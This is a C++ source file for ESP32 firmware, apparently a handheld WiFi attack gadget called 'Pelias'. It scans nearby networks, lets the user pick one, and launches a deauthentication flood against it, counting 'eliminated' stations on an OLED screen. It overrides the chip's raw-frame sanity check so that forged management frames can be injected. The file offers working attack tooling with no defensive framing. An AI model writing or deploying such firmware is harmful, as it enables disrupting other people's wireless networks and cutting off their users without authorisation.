#include <definitions.h>
#include <WiFi.h>
#include <esp32-hal-rgb-led.h>
#include <esp_system.h>
#include <string.h>

#include <attacks/deauth.h>

Adafruit_SH1106G display(SCREEN_WIDTH, SCREEN_HEIGHT,
                         OLED_MOSI, OLED_CLK, OLED_DC, OLED_RESET, OLED_CS);
extern "C" int ieee80211_raw_frame_sanity_check(int32_t a, int32_t b, int32_t c)
{
    return 0;
}
namespace
{
  enum Screen
  {
    SCREEN_MENU,
    SCREEN_SCAN_RESULTS,
    SCREEN_SELECTED_NETWORK,
    SCREEN_NETWORK_INFO
  };

  const char *menuItems[] = {"Scan WiFi", "Selected WiFi", "Deauth", "Sleep"};
  constexpr uint8_t MENU_ITEM_COUNT = sizeof(menuItems) / sizeof(menuItems[0]);
  constexpr uint8_t NETWORKS_PER_PAGE = 4;
  constexpr int MAX_SCAN_NETWORKS = 64;

  struct ScannedNetwork
  {
    char ssid[33];
    int32_t rssi;
    int channel;
  };

  Screen screen = SCREEN_MENU;
  uint8_t menuIndex = 0;
  int scanCount = 0;
  int networkIndex = 0;
  ScannedNetwork scannedNetworks[MAX_SCAN_NETWORKS] = {};
  int selectedNetworkIndex = -1;
  String selectedSsid;
  int32_t selectedRssi = 0;
  int selectedChannel = 0;
  bool deauthInit = false;
  int bootResetReason = 0;

  // For the periodic stats print in loop()
  uint32_t lastStatsMs = 0;
  uint32_t lastSnifferHits = 0;

  void drawMenu()
  {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SH110X_WHITE);
    display.setCursor(0, 0);
    display.print(F("Pelias Menu R"));
    display.println(bootResetReason);
    for (uint8_t i = 0; i < MENU_ITEM_COUNT; ++i)
    {
      display.setCursor(0, 16 + i * 12);
      display.print(i == menuIndex ? "> " : "  ");
      display.println(menuItems[i]);
    }
    display.display();
  }

  void drawScanResults()
  {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SH110X_WHITE);
    display.setCursor(0, 0);
    if (scanCount <= 0)
    {
      display.println(F("No WiFi networks"));
      display.setCursor(0, 16);
      display.println(F("OK: menu"));
    }
    else
    {
      display.printf("WiFi %d/%d\n", networkIndex + 1, scanCount);
      int first = networkIndex - NETWORKS_PER_PAGE + 1;
      if (first < 0)
        first = 0;
      for (int row = 0; row < NETWORKS_PER_PAGE && first + row < scanCount; ++row)
      {
        const int index = first + row;
        display.setCursor(0, 13 + row * 12);
        display.print(index == networkIndex ? "> " : "  ");
        const char *ssid = scannedNetworks[index].ssid[0]
                               ? scannedNetworks[index].ssid
                               : "<hidden>";
        char shortSsid[18];
        strncpy(shortSsid, ssid, sizeof(shortSsid) - 1);
        shortSsid[sizeof(shortSsid) - 1] = '\0';
        display.println(shortSsid);
      }
    }
    display.display();
  }

  void drawSelectedNetwork()
  {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SH110X_WHITE);
    display.setCursor(0, 0);
    display.println(F("Selected WiFi"));
    if (selectedSsid.length() == 0)
    {
      display.setCursor(0, 16);
      display.println(F("No network selected"));
    }
    else
    {
      display.setCursor(0, 16);
      display.println(selectedSsid);
      display.setCursor(0, 30);
      display.printf("RSSI: %ld dBm", (long)selectedRssi);
      display.setCursor(0, 42);
      display.printf("Channel: %d", selectedChannel);
    }
    display.setCursor(0, 56);
    display.print(F("OK: menu"));
    display.display();
  }

  void drawNetworkInfo()
  {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SH110X_WHITE);
    display.setCursor(0, 0);
    display.println(F("Deauth running"));
    display.setCursor(0, 14);
    display.print(F("TARGET: "));
    display.println(selectedSsid.length() ? selectedSsid : String(F("<hidden>")));

    display.drawRoundRect(5, 28, 118, 32, 4, SH110X_WHITE);
    display.setTextSize(2);
    display.setCursor(15, 38);
    display.print(F("SENT: "));
    display.print(eliminated_stations);

    display.setTextSize(1);
    if ((millis() / 500) % 2 == 0)
    {
      display.fillRect(100, 15, 25, 10, SH110X_WHITE);
      display.setTextColor(SH110X_BLACK);
      display.setCursor(102, 16);
      display.print(F("TX"));
      display.setTextColor(SH110X_WHITE);
    }

    display.display();
  }

  void scanWifi()
  {
    display.clearDisplay();
    display.setTextSize(1);
    display.setTextColor(SH110X_WHITE);
    display.setCursor(0, 24);
    display.println(F("Scanning WiFi..."));
    display.display();
    Serial.println(F("Scanning for WiFi networks..."));
    Serial.printf("[SCAN] heap before WiFi start: %lu bytes\n",
                  (unsigned long)ESP.getFreeHeap());

    WiFi.scanDelete();
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(100);
    const int foundNetworks = WiFi.scanNetworks(false, true, true, 150);
    scanCount = foundNetworks > MAX_SCAN_NETWORKS ? MAX_SCAN_NETWORKS : foundNetworks;
    if (scanCount < 0)
      scanCount = 0;

    for (int i = 0; i < scanCount; ++i)
    {
      String ssid = WiFi.SSID(i);
      ssid.toCharArray(scannedNetworks[i].ssid, sizeof(scannedNetworks[i].ssid));
      scannedNetworks[i].rssi = WiFi.RSSI(i);
      scannedNetworks[i].channel = WiFi.channel(i);
    }
    networkIndex = 0;
    screen = SCREEN_SCAN_RESULTS;

    Serial.printf("[SCAN] finished: %d networks (stored %d), heap %lu bytes\n",
                  foundNetworks, scanCount, (unsigned long)ESP.getFreeHeap());
    drawScanResults();
  }

  void moveNetwork(int direction)
  {
    if (scanCount <= 0)
      return;
    networkIndex += direction;
    if (networkIndex < 0)
      networkIndex = scanCount - 1;
    else if (networkIndex >= scanCount)
      networkIndex = 0;
    drawScanResults();
  }

  void selectNetwork()
  {
    if (scanCount <= 0)
      return;
    selectedSsid = scannedNetworks[networkIndex].ssid;
    selectedRssi = scannedNetworks[networkIndex].rssi;
    selectedChannel = scannedNetworks[networkIndex].channel;
    selectedNetworkIndex = networkIndex;
    Serial.printf("Selected WiFi: %s (RSSI %ld dBm, channel %d)\n",
                  selectedSsid.c_str(), (long)selectedRssi, selectedChannel);
    screen = SCREEN_SELECTED_NETWORK;
    drawSelectedNetwork();
  }

  void handleButtonEvent(ButtonEvent event)
  {
    switch (event)
    {
    case EV_UP_DOWN:
      if (screen == SCREEN_MENU)
      {
        menuIndex = (menuIndex + MENU_ITEM_COUNT - 1) % MENU_ITEM_COUNT;
        beep(1200, 25);
        drawMenu();
      }
      else if (screen == SCREEN_SCAN_RESULTS)
        moveNetwork(-1);
      break;
    case EV_DOWN_DOWN:
      if (screen == SCREEN_MENU)
      {
        menuIndex = (menuIndex + 1) % MENU_ITEM_COUNT;
        beep(1200, 25);
        drawMenu();
      }
      else if (screen == SCREEN_SCAN_RESULTS)
        moveNetwork(1);
      break;
    case EV_OK_DOWN:
      if (screen == SCREEN_MENU)
      {
        if (menuIndex == 0)
        {
          scanWifi();
        }
        else if (menuIndex == 1)
        {
          screen = SCREEN_SELECTED_NETWORK;
          drawSelectedNetwork();
        }
        else if (menuIndex == 2)
        {
          if (selectedNetworkIndex < 0)
          {
            Serial.println(F("No AP selected; run Scan WiFi first"));
          }
          else
          {
            // Keep Wi-Fi in STA mode; the scan cache must still be valid
            // when init_deauth() calls WiFi.BSSID(). We have NOT called
            // scanDelete() since the scan, so the cache is alive.
            WiFi.mode(WIFI_STA);
            deauthInit = init_deauth(selectedNetworkIndex,
                                     DEAUTH_TYPE_ALL,
                                     7,
                                     selectedChannel);
            if (deauthInit)
            {
              start_deauth();
              perform_deauth();
            }
            lastStatsMs = millis();
            lastSnifferHits = 0;
            screen = SCREEN_NETWORK_INFO;
            drawNetworkInfo();
          }
        }
        else
        {
          display.clearDisplay();
          display.setCursor(0, 0);
          display.println("^_^ SLEEPing...");
          display.display();
          sleep_now();
        }
      }
      else if (screen == SCREEN_SCAN_RESULTS)
        selectNetwork();
      else
      {
        if (screen == SCREEN_NETWORK_INFO && deauthInit)
        {
          stop_deauth();
          deauthInit = false;
        }
        screen = SCREEN_MENU;
        drawMenu();
      }
      break;
    case EV_OK_HOLD:
      if (screen != SCREEN_MENU)
      {
        if (screen == SCREEN_NETWORK_INFO && deauthInit)
        {
          stop_deauth();
          deauthInit = false;
        }
        screen = SCREEN_MENU;
        drawMenu();
      }
      break;
    default:
      break;
    }
  }
}

void setup()
{
  Serial.begin(115200);
  delay(100);
  bootResetReason = (int)esp_reset_reason();
  Serial.printf("Boot reset reason: %d\n", bootResetReason);
  rgbLedWrite(RGB_BUILTIN, 0, 0, 0);
  init_io();
  Serial.printf("Wakeup cause: %d\n", (int)esp_sleep_get_wakeup_cause());
  drawMenu();
}

void loop()
{
  handleButtonEvent(pull_button_event());

  if (screen == SCREEN_NETWORK_INFO && deauthInit)
  {
    drawNetworkInfo();

    // Periodic stats: helps tell "sniffer not firing" vs "sniffer firing but
    // filter rejecting everything".
    if (millis() - lastStatsMs >= 1000)
    {
      lastStatsMs = millis();
      uint32_t hits = sniffer_hits;
      Serial.printf("[STATS] sniffer_hits=%lu (+%lu) eliminated=%d\n",
                    (unsigned long)hits,
                    (unsigned long)(hits - lastSnifferHits),
                    eliminated_stations);
      lastSnifferHits = hits;
    }
  }
}
